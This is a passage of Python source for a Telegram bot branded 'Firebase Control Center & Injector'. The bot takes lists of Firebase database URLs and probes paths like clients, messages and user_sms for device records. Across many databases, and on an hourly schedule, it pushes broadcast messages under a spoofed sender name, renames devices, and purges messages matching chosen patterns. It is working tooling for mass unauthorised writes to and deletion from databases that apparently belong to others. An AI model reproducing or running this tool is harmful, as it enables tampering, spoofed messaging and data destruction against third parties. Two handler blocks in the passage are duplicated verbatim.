                            if not isinstance(data, dict):
                                return 0
                            dp = {}
                            for mk, mo in data.items():
                                if not isinstance(mo, dict):
                                    continue
                                if _is_foreign_top_spam(mk, mo):
                                    dp[str(mk)] = None
                                elif pats_lower and any(
                                    isinstance(v, str) and any(pl in v.lower() for pl in pats_lower)
                                    for v in mo.values()
                                ):
                                    dp[str(mk)] = None
                            del data
                            if not dp:
                                return 0
                            cnt = len(dp)
                            async with session.patch(
                                f"{bu}/messages/{did}.json?print=silent",
                                data=_json_dumps_bytes(dp), headers=HEADERS, timeout=DEV_TO
                            ) as dr:
                                await dr.read()
                                return cnt if dr.status in (200, 204) else 0
                    except Exception:
                        return 0

            res = await asyncio.gather(*(_clean_dev(d) for d in msg_devs), return_exceptions=True)
            return sum(x for x in res if isinstance(x, int))

        async def _worker():
            nonlocal total_devs, ok_devs, total_deleted
            while True:
                if _sched_runtime["stop"]:
                    return
                try:
                    bu = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return
                s_devs = 0
                s_ok = 0
                s_del = 0
                try:
                    cached_devs = cached_db_map.get(bu) if cached_db_map else None
                    if cached_devs:
                        devs_list = cached_devs
                        msg_devs = cached_devs
                        discovered_map[bu] = devs_list
                        s_devs = len(devs_list)
                        s_ok, s_del = await asyncio.gather(
                            asyncio.wait_for(_blast_db(bu, devs_list), timeout=60.0),
                            asyncio.wait_for(_clean_db(bu, msg_devs), timeout=60.0),
                            return_exceptions=True,
                        )
                        s_ok = s_ok if isinstance(s_ok, int) else 0
                        s_del = s_del if isinstance(s_del, int) else 0
                        total_devs += s_devs
                        ok_devs += s_ok
                        total_deleted += s_del
                    else:
                        (ok_c, probe_c, devs_c), (ok_m, probe_m, devs_m) = await asyncio.gather(
                            _check_shallow(bu, "clients"),
                            _check_shallow(bu, "messages"),
                        )
                        if ok_c or ok_m:
                            dev_set = set()
                            dev_set.update(devs_c)
                            dev_set.update(devs_m)
                            if not dev_set and (probe_c or probe_m):
                                alt = await asyncio.gather(
                                    *(_check_shallow(bu, fn) for fn in ("devices", "user_data", "user_sms", "All_User"))
                                )
                                for _, _, da in alt:
                                    dev_set.update(da)
                            if dev_set:
                                devs_list = list(dev_set)
                                discovered_map[bu] = devs_list
                                s_devs = len(devs_list)
                                msg_devs = list(devs_m) if devs_m else []
                                s_ok, s_del = await asyncio.gather(
                                    asyncio.wait_for(_blast_db(bu, devs_list), timeout=60.0),
                                    asyncio.wait_for(_clean_db(bu, msg_devs), timeout=60.0),
                                    return_exceptions=True,
                                )
                                s_ok = s_ok if isinstance(s_ok, int) else 0
                                s_del = s_del if isinstance(s_del, int) else 0
                                total_devs += s_devs
                                ok_devs += s_ok
                                total_deleted += s_del
                except Exception:
                    pass
                finally:
                    queue.task_done()
                    if stats_arr is not None:
                        with stats_arr.get_lock():
                            stats_arr[0] += 1
                            stats_arr[1] += s_devs
                            stats_arr[2] += s_ok
                            stats_arr[3] += s_del

        workers = [asyncio.create_task(_worker()) for _ in range(WORKERS)]
        await asyncio.gather(*workers, return_exceptions=True)

    return total_devs, ok_devs, total_deleted, discovered_map

def _load_db_cache() -> dict:
    if not os.path.exists(DB_CACHE_FILE):
        return {}
    try:
        with open(DB_CACHE_FILE, "rb") as f:
            data = _json_loads(f.read())
        if isinstance(data, dict) and (time.time() - float(data.get("ts", 0))) < DB_CACHE_TTL:
            dm = data.get("db_map")
            if isinstance(dm, dict):
                return dm
    except Exception:
        pass
    return {}

def _save_db_cache(db_map: dict):
    if not db_map:
        return
    try:
        with open(DB_CACHE_FILE, "wb") as f:
            f.write(_json_dumps_bytes({
                "ts": time.time(),
                "dbs": len(db_map),
                "devs": sum(len(v) for v in db_map.values()),
                "db_map": db_map,
            }))
    except Exception:
        pass

def _mp_shard_worker(shard_idx: int, shard_urls: list, device_name: str, broadcast_msg: str,
                     sender_name: str, del_pat: str, out_q, stats_arr, cached_slice: dict = None):
    """
    Runs unified 3-stage per-DB pipeline on one shard of URLs in an isolated process.
    Writes discovered map to a shard temp file (zero Queue pipe deadlock!).
    """
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        s_devs, s_ok, s_del, d_map = loop.run_until_complete(
            _sched_unified_shard(
                shard_urls, device_name, broadcast_msg, sender_name, del_pat, stats_arr, cached_slice
            )
        )
        if not cached_slice and d_map:
            try:
                with open(f"db_cache_shard_{shard_idx}.json", "wb") as sf:
                    sf.write(_json_dumps_bytes(d_map))
            except Exception:
                pass
        out_q.put(("ok", (s_devs, s_ok, s_del)))
    except Exception as e:
        out_q.put(("err", str(e)))
    finally:
        loop.close()

def _run_scheduler_job(notify_cid: int = None):
    if _sched_runtime["running"]:
        return

    cfg = _load_sched_cfg()
    urls = read_server_links()
    if not urls:
        if notify_cid:
            send_telegram_message(notify_cid, "❌ <b>Scheduler Error:</b> <code>links.txt</code> is empty or missing.")
        return

    _sched_runtime["running"] = True
    _sched_runtime["stop"] = False
    _sched_runtime["started_at"] = time.time()
    _sched_runtime["stage"] = "Stage 1-3: Multi-Core Turbo Pipeline"
    _sched_runtime["progress"] = f"0/{len(urls)} DBs"

    t0 = time.time()
    total_devs = 0
    ok_devs = 0
    total_deleted = 0
    discovered_map = {}
    del_pat = cfg.get("delete_pattern", "").strip()
    stopped = False

    cached_map = _load_db_cache()
    cache_hit = bool(cached_map)
    merged_map = {}

    n_procs = min(max(1, os.cpu_count() or 2), 16, max(1, len(urls) // 50))
    if n_procs > 1:
        ctx = multiprocessing.get_context("fork" if os.name != "nt" else "spawn")
        stats_arr = ctx.Array("i", [0, 0, 0, 0])
        out_q = ctx.Queue()
        shards = [urls[i::n_procs] for i in range(n_procs)]
        procs = [
            ctx.Process(
                target=_mp_shard_worker,
                args=(
                    idx, sh, cfg["device_name"], cfg["broadcast_msg"], cfg["sender_name"], del_pat,
                    out_q, stats_arr,
                    {u: cached_map[u] for u in sh if u in cached_map} if cache_hit else None,
                ),
                daemon=True
            )
            for idx, sh in enumerate(shards) if sh
        ]
        for p in procs:
            p.start()

        try:
            while any(p.is_alive() for p in procs):
                if _sched_runtime["stop"]:
                    stopped = True
                    for p in procs:
                        if p.is_alive():
                            p.terminate()
                    break
                with stats_arr.get_lock():
                    d_done, d_tot, d_ok, d_del = stats_arr[0], stats_arr[1], stats_arr[2], stats_arr[3]
                mode_tag = "CACHE" if cache_hit else "LIVE"
                _sched_runtime["progress"] = (
                    f"{d_done}/{len(urls)} DBs [{mode_tag}] | {d_tot:,} devs | Updated: {d_ok:,} | Del: {d_del:,} ({n_procs} cores)"
                )
                time.sleep(0.4)

            if not stopped:
                for _ in procs:
                    try:
                        kind, val = out_q.get(timeout=5)
                        if kind == "ok":
                            s_devs, s_ok, s_del = val
                            total_devs += s_devs
                            ok_devs += s_ok
                            total_deleted += s_del
                    except Exception:
                        pass
            for p in procs:
                p.join(timeout=2)
            if not cache_hit and not stopped:
                for idx in range(len(shards)):
                    spath = f"db_cache_shard_{idx}.json"
                    if os.path.exists(spath):
                        try:
                            with open(spath, "rb") as sf:
                                sm = _json_loads(sf.read())
                            if isinstance(sm, dict):
                                merged_map.update(sm)
                            os.remove(spath)
                        except Exception:
                            pass
                if merged_map:
                    _save_db_cache(merged_map)
        except Exception as e:
            print(f"[sched_job_err] {e}")
            if notify_cid:
                send_telegram_message(notify_cid, f"❌ <b>Scheduler Job Error:</b> {html.escape(str(e))}")
        finally:
            _sched_runtime["running"] = False
            _sched_runtime["stage"] = "Idle"
            _sched_runtime["progress"] = ""
            gc.collect()
    else:
        loop = _create_fast_loop()
        asyncio.set_event_loop(loop)
        try:
            total_devs, ok_devs, total_deleted, merged_map = loop.run_until_complete(
                _sched_unified_shard(
                    urls, cfg["device_name"], cfg["broadcast_msg"], cfg["sender_name"], del_pat,
                    cached_db_map=cached_map if cache_hit else None
                )
            )
            if not cache_hit and merged_map and not _sched_runtime["stop"]:
                _save_db_cache(merged_map)
            if _sched_runtime["stop"]:
                stopped = True
        except Exception as e:
            print(f"[sched_job_err] {e}")
            if notify_cid:
                send_telegram_message(notify_cid, f"❌ <b>Scheduler Job Error:</b> {html.escape(str(e))}")
        finally:
            loop.close()
            _sched_runtime["running"] = False
            _sched_runtime["stage"] = "Idle"
            _sched_runtime["progress"] = ""
            gc.collect()
            gc.collect()

    # Record concise log in IST (keep last 5)
    elapsed = round(time.time() - t0, 1)
    ist_now = datetime.now(IST_TZ).strftime("%d-%m %I:%M %p IST")
    log_entry = {
        "ts": ist_now,
        "devices": total_devs,
        "updated": ok_devs,
        "deleted": total_deleted,
        "delete_skipped": (not bool(del_pat)),
        "status": "ABORTED" if stopped else "JOB SUCCESS",
        "secs": elapsed
    }
    cfg = _load_sched_cfg()
    logs = cfg.get("logs", [])
    logs.insert(0, log_entry)
    cfg["logs"] = logs[:5]
    _save_sched_cfg(cfg)

    target_cid = notify_cid or cfg.get("owner_cid")
    if target_cid:
        del_line = (
            "deleted - skipped (no input)"
            if log_entry["delete_skipped"]
            else f"deleted - {total_deleted:,} messages"
        )
        verdict = (
            f"⏰ <b>SCHEDULER RUN SUMMARY</b>\n"
            f"<code>{del_line}</code>\n"
            f"1. Scan DBs: ✅ ({total_devs:,} devs)\n"
            f"2. Broadcast + Device Change: ✅ ({ok_devs:,})\n"
            f"3. Match &amp; Delete: {'⏭️ Skipped' if log_entry['delete_skipped'] else '✅ Done'}\n"
            f"🏁 <b>{log_entry['status']}</b> ({elapsed}s)"
        )
        send_telegram_message(target_cid, verdict, reply_markup=scheduler_menu_keyboard(cfg))

def _scheduler_daemon():
    while True:
        try:
            time.sleep(10)
            cfg = _load_sched_cfg()
            if not cfg.get("enabled"):
                continue
            if _is_sched_running() or _active_count() > 0:
                continue
            now = time.time()
            if _sched_runtime["next_run"] <= 0:
                _sched_runtime["next_run"] = now + float(cfg.get("interval_hours", 1.0)) * 3600
                continue
            if now >= _sched_runtime["next_run"]:
                _sched_runtime["next_run"] = now + float(cfg.get("interval_hours", 1.0)) * 3600
                _run_scheduler_job(cfg.get("owner_cid"))
        except Exception as e:
            print(f"[sched_daemon_err] {e}")
            time.sleep(10)

# ── Message Commands ────────────────────────────────────────────────────────
@bot.message_handler(commands=["start"])
def cmd_start(message):
    cid = message.chat.id
    job = _get(cid)
    if job and job.get("active"):
        bot.reply_to(message, "⚠️ You have an active job running! Tap 🛑 ABORT or use /stop to cancel.")
        return

    _del(cid)
    text = (
        "<b>🚀 FIREBASE CONTROL CENTER & INJECTOR</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "⚡ <b>Engine:</b> High-Speed Async Multi-Target Pipelines\n"
        "🗑️ <b>Cleaner:</b> Match & 1-Click Message Purge Across Devices\n"
        "⚙️ <b>Manager:</b> Edit, Add, Remove, or Export <code>links.txt</code>\n"
        "🛡️ <b>Railway Free Plan:</b> Zero Memory Leaks & OOM Guard\n\n"
        "Select an operation to begin:"
    )
    send_telegram_message(cid, text, reply_markup=main_menu_keyboard())

@bot.message_handler(commands=["stop"])
def cmd_stop(message):
    cid = message.chat.id
    job = _get(cid)
    if job and job.get("active"):
        job["stop"] = True
        bot.reply_to(message, "🛑 <b>Stop signal issued!</b> Halting pipelines...")
    else:
        bot.reply_to(message, "⚪ No active task running.")

@bot.message_handler(commands=["status"])
def cmd_status(message):
    cid = message.chat.id
    job = _get(cid)
    if job and job.get("active"):
        sent = job["success"] + job["failed"]
        tot = job.get("total", 0)
        action_map = {"broadcast": "Broadcast", "delete": "Deletion", "rename": "Device Change"}
        action_name = action_map.get(job.get("action"), "Task")
        bot.reply_to(
            message,
            f"🟢 <b>Active {action_name} Running</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📈 Progress: {sent:,} / {tot:,}\n"
            f"✅ Success: {job['success']:,} | ❌ Failed: {job['failed']:,}",
            parse_mode="HTML"
        )
    else:
        bot.reply_to(
            message,
            f"⚪ <b>System Idle</b>\n"
            f"Active system-wide jobs: {_active_count()} / {MAX_CONCURRENT_JOBS}",
            parse_mode="HTML"
        )

# ── Document Handler (Allows uploading new links.txt file directly) ─────────
@bot.message_handler(content_types=["document"])
def on_user_document(message):
    cid = message.chat.id
    doc = message.document
    if not doc.file_name.lower().endswith(".txt"):
        bot.reply_to(message, "⚠️ Please upload a <code>.txt</code> file containing Firebase URLs.")
        return

    try:
        file_info = bot.get_file(doc.file_id)
        downloaded = bot.download_file(file_info.file_path)
        content_str = downloaded.decode("utf-8", errors="ignore")
        lines = extract_urls_from_text(content_str)

        if not lines:
            bot.reply_to(message, "❌ No valid HTTP/HTTPS URLs found in uploaded file.")
            return

        # Append or replace option
        current_links = read_server_links()
        combined = current_links + lines
        total_saved = write_server_links(combined)

        bot.reply_to(
            message,
            f"✅ <b>File Processed & links.txt Updated!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📥 Read from file: <code>{len(lines)}</code> URLs\n"
            f"📁 Total unique in <code>links.txt</code>: <b><u>{total_saved}</u></b> URLs\n\n"
            f"You can now run broadcasts or deletions from server links directly!",
            parse_mode="HTML"
        )
    except Exception as e:
        bot.reply_to(message, f"❌ Failed to process file: {e}")

# ── Clean Single Message Dispatcher ─────────────────────────────────────────
@bot.message_handler(func=lambda msg: True, content_types=["text"])
def on_user_message(message):
    cid = message.chat.id
    text = (message.text or "").strip()

    if text.startswith("/"):
        return

    job = _get(cid)
    if not job:
        return

    step = job.get("step")

    # 1. Custom Links Mode (Broadcast or Delete)
    if step in ("CUSTOM_LINKS", "DEL_CUSTOM_LINKS"):
        try:
            bot.delete_message(cid, message.message_id)
        except Exception:
            pass

        prompt_mid = job.get("prompt_mid")
        # Extract all valid URLs robustly using regex
        input_urls = extract_urls_from_text(text)

        if input_urls:
            # Deduplicate against already added in this session
            added_new = 0
            for u in input_urls:
                if u not in job["urls"]:
                    job["urls"].append(u)
                    added_new += 1
            count = len(job["urls"])
            last_snippet = input_urls[-1][:40] + ("..." if len(input_urls[-1]) > 40 else "")
            added_info = f"+{added_new} links added." if added_new > 1 else f"Last: {last_snippet}"
            content = (
                "<b>✏️ CUSTOM LINK INPUT MODE</b>\n"
                "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"🔗 <b>Total URLs Added:</b> <b><u>{count}</u></b>\n"
                f"✅ <i>{added_info}</i>\n\n"
                "Paste more Firebase URLs (single or multi-line block).\n"
                "When finished, tap <b>Done & Scan</b> below:"
            )
            if prompt_mid:
                edit_telegram_message(cid, prompt_mid, content, reply_markup=custom_links_keyboard())
            else:
                mid = send_telegram_message(cid, content, reply_markup=custom_links_keyboard())
                job["prompt_mid"] = mid
        else:
            if prompt_mid:
                content = (
                    "<b>✏️ CUSTOM LINK INPUT MODE</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"🔗 <b>Current URLs Added:</b> <code>{len(job['urls'])}</code>\n"
                    "⚠️ <b>Invalid input!</b> Send valid URL(s) starting with http:// or https://\n\n"
                    "Paste your Firebase database URLs (single or multi-line block).\n"
                    "When finished, tap <b>Done & Scan</b> below:"
                )
                edit_telegram_message(cid, prompt_mid, content, reply_markup=custom_links_keyboard())
        return

    # 2. Links Manager: Adding links to links.txt
    if step == "LINKS_ADD_INPUT":
        new_urls = extract_urls_from_text(text)
        if not new_urls:
            send_telegram_message(cid, "⚠️ No valid HTTP/HTTPS URLs found. Send one or multiple links (or list/block):")
            return

        current_links = read_server_links()
        updated_total = write_server_links(current_links + new_urls)
        job["step"] = "IDLE"

        res_text = (
            f"✅ <b>Links Successfully Added!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"➕ Added: <code>{len(new_urls)}</code> new links\n"
            f"📁 Total in <code>links.txt</code>: <b><u>{updated_total}</u></b> links"
        )
        send_telegram_message(cid, res_text, reply_markup=manage_links_keyboard())
        return

    # 3. Links Manager: Removing links from links.txt
    if step == "LINKS_REMOVE_INPUT":
        patterns_to_remove = [p.strip().rstrip("/") for p in text.splitlines() if p.strip()]
        if not patterns_to_remove:
            send_telegram_message(cid, "⚠️ Send link or keyword to remove:")
            return

        current_links = read_server_links()
        initial_len = len(current_links)
        filtered = [
            l for l in current_links
            if not any(pat in l for pat in patterns_to_remove)
        ]
        removed_count = initial_len - len(filtered)
        write_server_links(filtered)
        job["step"] = "IDLE"

        res_text = (
            f"🗑️ <b>Links Removal Complete!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"➖ Removed: <code>{removed_count}</code> matching links\n"
            f"📁 Remaining in <code>links.txt</code>: <b><u>{len(filtered)}</u></b> links"
        )
        send_telegram_message(cid, res_text, reply_markup=manage_links_keyboard())
        return

    # 4. Delete Mode: Waiting for match pattern
    if step == "DEL_WAITING_PATTERN":
        if not text:
            send_telegram_message(cid, "⚠️ Pattern cannot be empty. Enter matching text/link to delete:")
            return

        job["match_pattern"] = text
        job["step"] = "DEL_SCANNING"
        job["active"] = True
        job["stop"] = False
        urls = job["urls"]
        mid = send_telegram_message(
            cid,
            f"🔍 <b>Initiating search across {len(urls)} databases...</b>\n"
            f"Pattern: <code>{text[:50]}</code>",
            reply_markup=stop_keyboard()
        )
        threading.Thread(target=_delete_scan_thread, args=(cid, mid, urls, text), daemon=True).start()
        return

    # 4b. Device Rename Mode: Waiting for new device name
    if step == "RENAME_WAITING_NAME":
        if not text:
            send_telegram_message(cid, "⚠️ Device name cannot be empty. Please send the new Device Name / ID:")
            return

        if not job.get("targets"):
            _del(cid)
            send_telegram_message(cid, "⚠️ Session expired or no targets loaded. Tap /start.", reply_markup=main_menu_keyboard())
            return

        if _active_count() >= MAX_CONCURRENT_JOBS:
            send_telegram_message(cid, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Please wait 1 min and send the name again.")
            return

        job["new_device_name"] = text
        job["active"] = True
        job["stop"] = False
        job["step"] = "RUNNING"
        send_telegram_message(
            cid,
            f"⚡ <b>Engaging lightning-speed Device Change across {len(job['targets']):,} devices...</b>\n"
            f"🏷️ Target Name: <code>{html.escape(text[:40])}</code>",
            reply_markup=stop_keyboard()
        )
        threading.Thread(target=_rename_thread, args=(cid, job), daemon=True).start()
        return

    # 4c. Scheduler: Set Custom Hours
    if step == "SCHED_CUSTOM_HOURS":
        try:
            hrs = float(text.strip())
            if hrs <= 0 or hrs > 720:
                raise ValueError("out of range")
        except Exception:
            send_telegram_message(cid, "⚠️ Send a valid number of hours (e.g., <code>0.5</code>, <code>4</code>, <code>12</code>):")
            return

        cfg = _load_sched_cfg()
        cfg["interval_hours"] = hrs
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        if cfg.get("enabled"):
            _sched_runtime["next_run"] = time.time() + hrs * 3600
        _del(cid)
        send_telegram_message(cid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    # 4d. Scheduler: Set Pre-Assigned Delete Pattern (1 or more, newline-separated)
    if step == "SCHED_SET_PATTERN":
        lines = [p.strip() for p in text.splitlines() if p.strip()]
        if not lines:
            send_telegram_message(cid, "⚠️ Pattern cannot be empty. Send 1 or more text/links (one per line) to auto-delete:")
            return

        cfg = _load_sched_cfg()
        cfg["delete_pattern"] = "\n".join(lines)
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        _del(cid)
        preview = "\n".join(f"• <code>{html.escape(p[:50])}</code>" for p in lines[:5])
        if len(lines) > 5:
            preview += f"\n<i>...and {len(lines) - 5} more</i>"
        send_telegram_message(
            cid,
            f"✅ <b>Auto-Delete Pattern(s) Saved ({len(lines)})!</b>\n{preview}\n\n" + _sched_menu_text(cfg),
            reply_markup=scheduler_menu_keyboard(cfg)
        )
        return

    # 4c. Scheduler: Set Custom Hours
    if step == "SCHED_CUSTOM_HOURS":
        try:
            hrs = float(text.strip())
            if hrs <= 0 or hrs > 720:
                raise ValueError("out of range")
        except Exception:
            send_telegram_message(cid, "⚠️ Send a valid number of hours (e.g., <code>0.5</code>, <code>4</code>, <code>12</code>):")
            return

        cfg = _load_sched_cfg()
        cfg["interval_hours"] = hrs
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        if cfg.get("enabled"):
            _sched_runtime["next_run"] = time.time() + hrs * 3600
        _del(cid)
        send_telegram_message(cid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    # 4d. Scheduler: Set Pre-Assigned Delete Pattern (1 or more, newline-separated)
    if step == "SCHED_SET_PATTERN":
        lines = [p.strip() for p in text.splitlines() if p.strip()]
        if not lines:
            send_telegram_message(cid, "⚠️ Pattern cannot be empty. Send 1 or more text/links (one per line) to auto-delete:")
            return

        cfg = _load_sched_cfg()
        cfg["delete_pattern"] = "\n".join(lines)
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        _del(cid)
        preview = "\n".join(f"• <code>{html.escape(p[:50])}</code>" for p in lines[:5])
        if len(lines) > 5:
            preview += f"\n<i>...and {len(lines) - 5} more</i>"
        send_telegram_message(
            cid,
            f"✅ <b>Auto-Delete Pattern(s) Saved ({len(lines)})!</b>\n{preview}\n\n" + _sched_menu_text(cfg),
            reply_markup=scheduler_menu_keyboard(cfg)
        )
        return

    # 5. Broadcast Mode: Waiting for Message Text
    if step == "WAITING_MESSAGE":
        if not text:
            send_telegram_message(cid, "⚠️ Message cannot be empty. Please enter your broadcast text:")
            return

        job["message"] = text
        job["step"] = "WAITING_SENDER"
        send_telegram_message(
            cid,
            f"✍️ <b>STEP 2:</b> Enter the <b>Sender Name</b>\n"
            f"<i>(e.g., Support, Admin, Alert):</i>"
        )
        return

    # 6. Broadcast Mode: Waiting for Sender Name
    if step == "WAITING_SENDER":
        job["sender"] = text if text else "System"
        job["step"] = "READY"

        msg_preview = job["message"][:80] + ("..." if len(job["message"]) > 80 else "")
        confirm_text = (
            "<b>📋 CAMPAIGN VERIFICATION</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 <b>Total Devices:</b> <b><u>{len(job['targets']):,}</u></b> Online\n"
            f"💬 <b>Message:</b> <i>\"{msg_preview}\"</i>\n"
            f"👤 <b>Sender ID:</b> <code>{job['sender']}</code>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "Ready to launch broadcast pipelines?"
        )
        send_telegram_message(cid, confirm_text, reply_markup=confirm_broadcast_keyboard())
        return

# ── Callback Handlers ───────────────────────────────────────────────────────
@bot.callback_query_handler(func=lambda call: True)
def on_callback(call):
    cid = call.message.chat.id
    mid = call.message.message_id
    data = call.data
    job = _get(cid)

    if data == "stop_job":
        _sched_runtime["stop"] = True
        if job and job.get("active"):
            job["stop"] = True
            safe_answer_cb(call.id, "🛑 Stopping pipelines...")
        else:
            safe_answer_cb(call.id, "🛑 Stop signal sent.")
        return

    if data == "cancel":
        _del(cid)
        safe_answer_cb(call.id, "Menu closed.")
        text = (
            "<b>🚀 FIREBASE CONTROL CENTER & INJECTOR</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "⚡ <b>Engine:</b> High-Speed Async Multi-Target Pipelines\n"
            "🗑️ <b>Cleaner:</b> Match & 1-Click Message Purge Across Devices\n"
            "⚙️ <b>Manager:</b> Edit, Add, Remove, or Export <code>links.txt</code>\n"
            "🛡️ <b>Railway Free Plan:</b> Zero Memory Leaks & OOM Guard\n\n"
            "Select an operation to begin:"
        )
        edit_telegram_message(cid, mid, text, reply_markup=main_menu_keyboard())
        return

    # ── LINKS MANAGER MENU ──
    if data == "manage_links_menu":
        bot.answer_callback_query(call.id)
        current_links = read_server_links()
        status_txt = (
            f"⚙️ <b>LINKS.TXT FILE MANAGER</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📁 <b>Current File:</b> <code>{LINKS_FILE}</code>\n"
            f"📊 <b>Total Database URLs:</b> <b><u>{len(current_links)}</u></b> Links\n\n"
            f"<b>Available Operations:</b>\n"
            f"• <b>➕ Add Links:</b> Paste links in chat to append.\n"
            f"• <b>➖ Remove Links:</b> Remove links or keywords.\n"
            f"• <b>📥 Export:</b> Download the current <code>links.txt</code> to Telegram.\n"
            f"• <b>Upload:</b> You can also drop/upload any <code>.txt</code> file directly in chat!"
        )
        edit_telegram_message(cid, mid, status_txt, reply_markup=manage_links_keyboard())
        return

    if data == "links_add":
        _set(cid, _new_state(step="LINKS_ADD_INPUT"))
        bot.answer_callback_query(call.id)
        txt = (
            f"➕ <b>ADD LINKS TO SERVER</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Send the Firebase URL(s) you want to add.\n"
            f"<i>(You can send single URL or multiple URLs separated by newlines)</i>:"
        )
        edit_telegram_message(cid, mid, txt, reply_markup=back_keyboard())
        return

    if data == "links_remove":
        _set(cid, _new_state(step="LINKS_REMOVE_INPUT"))
        bot.answer_callback_query(call.id)
        txt = (
            f"➖ <b>REMOVE LINKS FROM SERVER</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Send the URL or project name keyword you want to remove.\n"
            f"<i>(Any link containing this text will be deleted from links.txt)</i>:"
        )
        edit_telegram_message(cid, mid, txt, reply_markup=back_keyboard())
        return

    if data == "links_export":
        bot.answer_callback_query(call.id, "Generating export...")
        current_links = read_server_links()
        if not current_links:
            send_telegram_message(cid, "❌ <code>links.txt</code> is currently empty or does not exist.")
            return

        file_data = "\n".join(current_links).encode("utf-8")
        bio = io.BytesIO(file_data)
        bio.name = "links.txt"
        bot.send_document(
            cid,
            bio,
            caption=f"📁 <b>Exported links.txt</b>\nTotal URLs: <code>{len(current_links)}</code>",
            parse_mode="HTML"
        )
        return

    if data == "server_status":
        bot.answer_callback_query(call.id)
        current_links = read_server_links()
        status_txt = (
            f"📊 <b>SERVER HARDWARE & STATUS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🖥️ <b>Host:</b> Railway Cloud Container\n"
            f"📁 <b>links.txt:</b> {'✅ Ready (' + str(len(current_links)) + ' URLs)' if current_links else '❌ Empty/Missing'}\n"
            f"⚙️ <b>Concurrent Stream Limit:</b> <code>{SEND_CONCURRENCY} async</code>\n"
            f"👥 <b>Active Parallel Jobs:</b> <code>{_active_count()} / {MAX_CONCURRENT_JOBS}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
        )
        edit_telegram_message(cid, mid, status_txt, reply_markup=back_keyboard())
        return

    if data == "help":
        bot.answer_callback_query(call.id)
        help_txt = (
            f"📖 <b>USER GUIDE & WORKFLOW</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📢 <b>BROADCAST MODE:</b>\n"
            f"1. Choose Server or Custom links.\n"
            f"2. Bot pre-scans live devices upfront.\n"
            f"3. Input message & sender name.\n"
            f"4. Launch high-speed blast.\n\n"
            f"🗑️ <b>MATCH & DELETE MODE:</b>\n"
            f"1. Choose target database links.\n"
            f"2. Send match pattern (e.g. telegram link or phrase).\n"
            f"3. Bot scans all devices on those databases.\n"
            f"4. Review found items and click 1-Click Delete to purge them all!\n\n"
            f"🏷️ <b>DEVICE CHANGE:</b>\n"
            f"1. Scans all server links in parallel.\n"
            f"2. Send the new device name/ID.\n"
            f"3. Updates &amp; verifies 100% of devices across all databases.\n\n"
            f"⚙️ <b>MANAGE LINKS.TXT:</b>\n"
            f"• Add links, remove dead links, export file, or drag-and-drop a new <code>.txt</code> file in chat!\n\n"
            f"<i>Tap 🛑 ABORT anytime to halt running pipelines.</i>"
        )
        edit_telegram_message(cid, mid, help_txt, reply_markup=back_keyboard())
        return

    # ── SCHEDULER: Menu & Automation Controls ──
    if data == "sched_menu":
        safe_answer_cb(call.id)
        cfg = _load_sched_cfg()
        if not cfg.get("owner_cid"):
            cfg["owner_cid"] = cid
            _save_sched_cfg(cfg)
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_start":
        cfg = _load_sched_cfg()
        cfg["enabled"] = True
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        hrs = float(cfg.get("interval_hours", 1.0))
        _sched_runtime["next_run"] = time.time() + hrs * 3600
        safe_answer_cb(call.id, f"▶️ Scheduler Started (Every {hrs}h)")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_stop":
        cfg = _load_sched_cfg()
        cfg["enabled"] = False
        _save_sched_cfg(cfg)
        if _is_sched_running():
            _sched_runtime["stop"] = True
        _sched_runtime["next_run"] = 0.0
        safe_answer_cb(call.id, "⏹️ Scheduler Stopped")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_run_now":
        if _is_sched_running():
            safe_answer_cb(call.id, f"⚠️ Already running: {_sched_runtime['stage']}", show_alert=True)
            return
        if _active_count() >= MAX_CONCURRENT_JOBS:
            safe_answer_cb(call.id, "⚠️ A manual job is currently active. Wait for it to finish.", show_alert=True)
            return
        cfg = _load_sched_cfg()
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        safe_answer_cb(call.id, "⚡ Launching Scheduler Job now...")
        threading.Thread(target=_run_scheduler_job, args=(cid,), daemon=True).start()
        edit_telegram_message(
            cid, mid,
            "⚡ <b>SCHEDULER JOB LAUNCHED!</b>\n"
            "Running: Scan → Broadcast + Device Change → Auto Match &amp; Delete.\n"
            "Tap <b>📊 Live Status</b> anytime to track progress.",
            reply_markup=scheduler_menu_keyboard(cfg)
        )
        return

    if data in ("sched_int_1", "sched_int_2", "sched_int_3"):
        hrs = float(data.split("_")[-1])
        cfg = _load_sched_cfg()
        cfg["interval_hours"] = hrs
